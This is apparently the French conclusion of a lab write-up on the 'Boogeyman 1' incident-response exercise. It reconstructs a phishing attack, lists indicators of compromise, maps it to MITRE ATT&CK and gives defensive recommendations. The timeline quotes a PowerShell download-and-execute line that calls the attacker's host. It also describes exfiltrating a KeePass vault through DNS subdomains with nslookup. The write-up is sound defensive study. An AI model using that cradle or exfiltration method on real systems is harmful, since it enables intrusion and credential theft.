# Boogeyman 1 — 4. Conclusion : l'attaque complète

L'incident Boogeyman 1 reconstitue une attaque ciblée contre **Julianne**, du service financier de **Quick Logistics LLC** : d'un e-mail de phishing jusqu'au **vol de son coffre de mots de passe**, exfiltré discrètement par **DNS**. L'attaque est attribuée au groupe **Boogeyman**, qui vise le secteur de la logistique.

```text
E-mail (facture) ─► Archive chiffrée ─► LNK ─► PowerShell en mémoire ─► Outils ─► Vol des secrets ─► Exfiltration DNS
```

---

## 1. La chronologie

| # | Phase | Ce qui s'est passé |
|:-:|:--|:--|
| 1 | **Accès initial** (phishing) | E-mail de relance de facture usurpant **B Packaging Inc.**, avec une archive chiffrée (`Invoice.zip`) contenant un raccourci **`Invoice_20230103.lnk`** |
| 2 | **Exécution** | Le LNK lance un **PowerShell encodé** (Base64 UTF-16LE) : `iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')`, exécuté **en mémoire** (*fileless*) |
| 3 | **Téléchargement d'outils** | Depuis `files.bpakcaging.xyz` (`167.71.211.113`, serveur HTTP Python) : **Seatbelt** (`sb.exe`), **sqlite3** (`sq3.exe`) |
| 4 | **Command & Control** | Résultats des commandes envoyés en **POST** à **`cdn.bpakcaging.xyz`** |
| 5 | **Collecte** | Lecture des notes **Sticky Notes** (`plum.sqlite`), qui contiennent le **mot de passe maître** ; ciblage du coffre **KeePass** `protected_data.kdbx` |
| 6 | **Exfiltration** | Coffre encodé en **hexadécimal** et envoyé morceau par morceau dans des **sous-domaines DNS** avec **`nslookup`** |
| 7 | **Impact** | Avec le fichier `.kdbx` **et** son mot de passe, tous les identifiants de Julianne sont **effectivement compromis** |

---

## 2. Les indicateurs de compromission

| Type | Valeur |
|:--|:--|
| **Expéditeur** | `agriffin@bpakcaging.xyz` |
| **Relais e-mail** | Elastic Email |
| **Pièce jointe** | `Invoice.zip` (mot de passe `Invoice2023!`) → `Invoice_20230103.lnk` |
| **Domaines** | `files.bpakcaging[.]xyz`, `cdn.bpakcaging[.]xyz` |
| **IP** | `167.71.211.113` |
| **Outils** | `sb.exe` (Seatbelt), `sq3.exe` (sqlite3), `nslookup` |
| **Fichiers volés** | `plum.sqlite` (Sticky Notes), `protected_data.kdbx` (KeePass) |

---

## 3. Les techniques MITRE ATT&CK

| Phase | Technique | Identifiant |
|:--|:--|:--|
| Accès initial | Pièce jointe de spearphishing | T1566.001 |
| Exécution | Fichier malveillant ouvert par l'utilisateur (LNK) | T1204.002 |
| Exécution | PowerShell | T1059.001 |
| Évasion | Fichiers ou informations obfusqués (Base64) | T1027 |
| Téléchargement d'outils | Ingress Tool Transfer | T1105 |
| Discovery | Énumération du système (Seatbelt) | T1082 |
| Accès aux identifiants | Identifiants stockés dans des fichiers | T1552.001 |
| Exfiltration | Exfiltration par un protocole alternatif (DNS) | T1048 |

---

## 4. Recommandations

| Mesure | Objectif |
|:--|:--|
| **Réinitialiser tous les comptes** présents dans le coffre KeePass | Le coffre et son mot de passe sont entre les mains de l'attaquant |
| Bloquer les domaines `bpakcaging.xyz` et l'IP `167.71.211.113` | Couper l'infrastructure |
| Surveiller les **volumes DNS anormaux** et les sous-domaines longs | Détecter l'exfiltration DNS |
| Bloquer les **archives chiffrées** et les **LNK** en pièce jointe | Réduire la surface de phishing |
| Activer et centraliser la **journalisation PowerShell** | C'est elle qui a permis de reconstituer l'attaque |
| Sensibiliser à ne **jamais stocker de mot de passe** dans des notes | Sticky Notes contenait le mot de passe maître |

---

> [!TIP]
> **À retenir**
> - Un seul e-mail a suffi : **LNK → PowerShell en mémoire → vol du coffre de mots de passe**.
> - L'exfiltration par **DNS**, protocole souvent peu surveillé, est passée inaperçue.
> - Trois sources se complètent : **e-mail** (`dump.eml`), **logs PowerShell** (`powershell.json`), **capture réseau** (`capture.pcapng`).
